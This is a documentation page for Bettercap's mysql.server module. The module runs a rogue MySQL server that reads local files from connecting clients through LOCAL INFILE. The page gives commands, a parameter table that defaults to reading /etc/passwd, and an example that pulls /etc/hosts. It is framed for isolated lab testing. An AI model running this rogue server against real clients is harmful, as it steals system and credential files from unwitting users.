---
title: MySQL client safety (mysql.server)
description: Review the purpose of the Bettercap MySQL lab module and the client-side safeguards relevant to LOCAL INFILE handling.
sidebar:
  label: mysql.server (rogue)
---

Bettercap’s **mysql.server** module simulates an untrusted MySQL server to assess how a client handles local file requests. Exposure depends on client settings and file system permissions.

Use only isolated test clients and sample data. Review [MySQL’s guidance on local files](https://dev.mysql.com/doc/refman/8.4/en/load-data-local-security.html) for client restrictions and server identity checks.

See the [server comparison](/modules/ethernet/servers/introduction/) for other service types.

## How Tos

- [How to Steal Files with a Rogue MySQL Server](/how-to/network/rogue-mysql-file-theft/)

## Commands

### `mysql.server on`

Start the **rogue MySQL server**.

### `mysql.server off`

Stop the **rogue MySQL server**.

## Parameters

| Parameter              | Default               | Description                                                                      |
| ---------------------- | --------------------- | -------------------------------------------------------------------------------- |
| `mysql.server.address` | `<interface address>` | Address to bind the mysql server to.                                             |
| `mysql.server.infile`  | `/etc/passwd`         | File you want to read. UNC paths are also supported.                             |
| `mysql.server.outfile` |                       | If filled, the INFILE buffer will be saved to this path instead of being logged. |
| `mysql.server.port`    | `3306`                | Port to bind the mysql server to.                                                |

## Examples

Start the server and read `/etc/hosts` from connecting clients:

```bash
sudo bettercap -eval "set mysql.server.infile /etc/hosts; mysql.server on"
```

Connect to test and see the file output in bettercap:

```bash
mysql -u root -h 192.168.1.123 -pasdsasad --enable-local-infile
```
